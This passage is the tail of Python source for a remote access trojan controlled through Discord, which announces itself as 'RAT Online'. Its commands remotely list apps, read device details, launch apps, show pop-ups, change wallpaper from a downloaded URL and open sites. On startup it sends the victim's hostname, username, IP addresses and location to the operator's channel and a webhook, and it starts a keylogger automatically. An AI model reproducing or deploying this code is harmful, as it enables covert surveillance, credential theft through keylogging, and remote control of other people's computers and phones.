        await ctx.send(embed=e)
    else: await ctx.send("❌ Failed")

@bot.command(name='apps', aliases=['applist', 'packages', 'installed'])
async def apps(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    r = subprocess.run(['pm', 'list', 'packages', '-3'], capture_output=True, text=True)
    if r.returncode == 0:
        al = r.stdout.replace('package:', '').strip().split('\n')
        o = "📱 **Installed Apps**\n\n" + "\n".join(f"• {a}" for a in al[:50])
        if len(o) > 1900:
            with open('apps.txt', 'w') as f: f.write(o)
            await ctx.send(file=discord.File('apps.txt'))
            os.remove('apps.txt')
        else: await ctx.send(o)
    else: await ctx.send("❌ Failed")

@bot.command(name='deviceinfo', aliases=['device', 'phone', 'android'])
async def deviceinfo(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    try:
        props = subprocess.check_output(['getprop'], timeout=10)
        props = safe_decode(props)
        model = re.search(r'\[ro.product.model\]: \[(.*?)\]', props)
        brand = re.search(r'\[ro.product.brand\]: \[(.*?)\]', props)
        android = re.search(r'\[ro.build.version.release\]: \[(.*?)\]', props)
        sdk = re.search(r'\[ro.build.version.sdk\]: \[(.*?)\]', props)
        e = discord.Embed(title="📱 Device Info", color=0x4CAF50)
        e.add_field(name="Brand", value=f"`{brand.group(1) if brand else 'N/A'}`", inline=True)
        e.add_field(name="Model", value=f"`{model.group(1) if model else 'N/A'}`", inline=True)
        e.add_field(name="Android", value=f"`{android.group(1) if android else 'N/A'}`", inline=True)
        e.add_field(name="SDK", value=f"`{sdk.group(1) if sdk else 'N/A'}`", inline=True)
        await ctx.send(embed=e)
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='launchapp', aliases=['openapp', 'startapp'])
async def launchapp(ctx, package: str):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['am', 'start', '-n', f'{package}/.MainActivity'], capture_output=True)
    await ctx.send(f"🚀 Launched `{package}`")

@bot.command(name='mediaplay', aliases=['play'])
async def mediaplay(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['termux-media-player', 'play'], capture_output=True)
    await ctx.send("▶️ Playing")

@bot.command(name='mediapause', aliases=['pause'])
async def mediapause(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['termux-media-player', 'pause'], capture_output=True)
    await ctx.send("⏸️ Paused")

@bot.command(name='medianext', aliases=['next', 'skip'])
async def medianext(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_termux: await ctx.send("❌ Android only"); return
    subprocess.run(['input', 'keyevent', 'KEYCODE_MEDIA_NEXT'], capture_output=True)
    await ctx.send("⏭️ Next")

# ==================== FUN COMMANDS ====================
@bot.command(name='speak', aliases=['tts', 'say', 'talk'])
async def speak(ctx, *, text: str):
    if not is_ctrl(ctx): return
    if PLATFORM.is_termux:
        subprocess.run(['termux-tts-speak', text], capture_output=True)
        await ctx.send("🔊 Speaking...")
    elif PLATFORM.is_windows:
        subprocess.Popen(['powershell', '-Command', f'Add-Type -AssemblyName System.Speech; (New-Object System.Speech.Synthesis.SpeechSynthesizer).Speak("{text}")'], shell=True)
        await ctx.send("🔊 Speaking...")
    else: await ctx.send("❌ Not supported")

@bot.command(name='msgbox', aliases=['alert', 'popup', 'message'])
async def msgbox(ctx, *, message: str):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    import ctypes
    if '|' in message: title, text = message.split('|', 1)
    else: title, text = "System Message", message
    threading.Thread(target=lambda: ctypes.windll.user32.MessageBoxW(0, text.strip(), title.strip(), 0x40), daemon=True).start()
    await ctx.send("✅ Message shown")

@bot.command(name='wallpaper', aliases=['wp', 'background', 'desktop'])
async def wallpaper(ctx, url: str = None):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    try:
        import ctypes
        if ctx.message.attachments: url = ctx.message.attachments[0].url
        if not url: await ctx.send("❌ Provide URL or attach image"); return
        path = os.path.join(PLATFORM.temp_dir, 'wallpaper.jpg')
        r = requests.get(url, timeout=30)
        with open(path, 'wb') as f: f.write(r.content)
        ctypes.windll.user32.SystemParametersInfoW(20, 0, path, 3)
        await ctx.send("✅ Wallpaper changed")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='openurl', aliases=['browse', 'open', 'url', 'website'])
async def openurl(ctx, url: str):
    if not is_ctrl(ctx): return
    try:
        if PLATFORM.is_termux: subprocess.run(['termux-open-url', url], capture_output=True)
        else: import webbrowser; webbrowser.open(url)
        await ctx.send(f"🌐 Opened: {url}")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='beep', aliases=['sound', 'tone'])
async def beep(ctx, freq: int = 1000, duration: int = 500):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    try:
        import winsound
        winsound.Beep(freq, duration)
        await ctx.send(f"🔔 Beeped {freq}Hz for {duration}ms")
    except Exception as e: await ctx.send(f"❌ {e}")

@bot.command(name='ejectcd', aliases=['eject'])
async def ejectcd(ctx):
    if not is_ctrl(ctx): return
    if not PLATFORM.is_windows: await ctx.send("❌ Windows only"); return
    try:
        import ctypes
        ctypes.windll.winmm.mciSendStringW("set cdaudio door open", None, 0, None)
        await ctx.send("💿 CD drive ejected")
    except Exception as e: await ctx.send(f"❌ {e}")

# ==================== BOT EVENTS ====================
@bot.event
async def on_ready():
    ch = bot.get_channel(COMMAND_CHANNEL_ID)
    if ch:
        info = collect_info()
        e = discord.Embed(title="🟢 RAT Online", color=0x00ff00, timestamp=datetime.utcnow())
        e.set_thumbnail(url="https://i.imgur.com/AfFp7pu.png")
        e.add_field(name="🖥️ Platform", value=f"`{info.get('platform', 'N/A')}`", inline=True)
        e.add_field(name="🏠 Hostname", value=f"`{info.get('hostname', 'N/A')}`", inline=True)
        e.add_field(name="👤 User", value=f"`{info.get('username', 'N/A')}`", inline=True)
        e.add_field(name="🌐 Public IP", value=f"`{info.get('public_ip', 'N/A')}`", inline=True)
        e.add_field(name="🔌 Local IP", value=f"`{info.get('local_ip', 'N/A')}`", inline=True)
        e.add_field(name="📍 Location", value=f"`{info.get('city', 'N/A')}, {info.get('country', 'N/A')}`", inline=True)
        e.set_footer(text=f"Type {PREFIX}help for commands")
        await ch.send(embed=e)
    if AUTO_KEYLOGGER and not PLATFORM.is_termux: start_keylogger()

@bot.event
async def on_command_error(ctx, error):
    if isinstance(error, commands.MissingRequiredArgument):
        await ctx.send(f"❌ Missing argument: `{error.param.name}`\nUse `{PREFIX}help` for usage.")
    elif isinstance(error, commands.CommandNotFound):
        pass
    else:
        await ctx.send(f"❌ Error: {str(error)[:100]}")

# ==================== MAIN ====================
def main():
    try:
        info = collect_info()
        send_to_webhook(info)
    except: pass
    try: bot.run(BOT_TOKEN)
    except Exception as e: print(f"Error: {e}")

if __name__ == "__main__":

    main()
